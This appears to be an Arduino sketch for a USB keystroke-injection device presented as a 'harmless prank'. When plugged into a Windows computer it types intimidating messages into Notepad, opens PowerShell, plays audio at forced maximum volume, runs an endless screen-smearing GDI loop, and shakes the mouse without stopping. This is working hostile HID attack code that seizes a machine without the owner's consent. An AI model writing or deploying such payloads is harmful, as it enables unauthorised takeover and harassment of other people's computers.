#include "USB.h"
#include "USBHIDKeyboard.h"
#include "USBHIDMouse.h"

USBHIDKeyboard Keyboard;
USBHIDMouse Mouse;

// Custom function to type text smoothly character-by-character
void smartPrint(const char* text) {
  for (int i = 0; text[i] != '\0'; i++) {
    Keyboard.write(text[i]);
    delay(random(20, 50)); // Fast but reliable typing speed
  }
}

// Custom function to type text and hit Enter
void smartPrintln(const char* text) {
  smartPrint(text);
  Keyboard.write(KEY_RETURN);
  delay(150);
}

// Helper to handle quick key combos like Win+R
void openRunDialog() {
  Keyboard.press(KEY_LEFT_GUI); 
  Keyboard.press('r');
  delay(150); 
  Keyboard.releaseAll();
  delay(800); // Wait for the Run window to fully animate open
}

void setup() {
  // Initialize the USB HID components
  Keyboard.begin();
  USB.begin();
  Mouse.begin();
  
  delay(3000); // 3-second safety window to unplug the board if needed
  randomSeed(analogRead(0));

  // ==========================================
  // STEP 1: OPEN NOTEPAD & TYPE GLITCH TEXT
  // ==========================================
  openRunDialog();
  smartPrintln("notepad"); 
  delay(1200); // Wait for Notepad to load

  smartPrintln("hi.");
  smartPrintln("im watching you");
  smartPrintln("this is a harmless prank");
  smartPrintln("-Deadpixel x CyBoRgAiHaCkEr");
  smartPrintln("epireypw9 riu98woiyubnwmoiumewoJC09OUPREIP8y9p8toieru[a0er9'po'oijOPRoiuoirpumpirupvi98btpupbo");
  smartPrintln("eo7vo87nyo7rev6y87687vnr687s78etuyvsetuynutyoiunsytoaeituvyosiuytoiuystouiysoiuyntoiuyniuynouiyn");
  
  delay(1500); // Wait a brief moment for dramatic effect

  // ==========================================
  // STEP 2: OPEN POWERSHELL TERMINAL
  // ==========================================
  openRunDialog();
  smartPrintln("powershell"); 
  delay(5000); // Give PowerShell plenty of time to fully open and face focus

  // ==========================================
  // STEP 3: PLAY LOCAL AUDIO FILE & MAX VOLUME
  // ==========================================
  // Loads PresentationCore backend to natively handle the local MP3 file smoothly in the background
  smartPrintln("Add-Type -AssemblyName presentationCore; $m = New-Object System.Windows.Media.MediaPlayer; $m.Open(\"$env:USERPROFILE\\Downloads\\yourmusic.mp3\"); $m.Play();");
  delay(500);

  // Simulates hitting the 'Volume Up' media key 50 times to force full volume
  smartPrintln("$w = New-Object -ComObject Wscript.Shell; for($i=0; $i -lt 50; $i++) { $w.SendKeys([char]175) }");
  delay(500);

  // ==========================================
  // STEP 4: UNLEASH SIDEWAYS ESCALATOR GDI LOOP
  // ==========================================
  // Grabs the graphics Device Context (DC) and copies desktop frames 5 pixels to the right infinitely
  smartPrintln("$c = '[DllImport(\"user32.dll\")] public static extern IntPtr GetDC(IntPtr h); [DllImport(\"gdi32.dll\")] public static extern bool BitBlt(IntPtr d, int x, int y, int w, int h, IntPtr s, int sx, int sy, int r);'; Add-Type -MemberDefinition $c -Name GDI -Namespace Win32; $h = [Win32.GDI]::GetDC(0); while($true) { [Win32.GDI]::BitBlt($h, 5, 0, 1920, 1080, $h, 0, 0, 0x00CC0020); Start-Sleep -m 10 }");
}

void loop() {
  // ==========================================
  // STEP 5: MOUSE SHAKING MADNESS
  // ==========================================
  // Runs continuously in the background after setup completes
  delay(random(10, 40)); 
  int moveX = random(-50, 50);
  int moveY = random(-50, 50);
  Mouse.move(moveX, moveY);
}
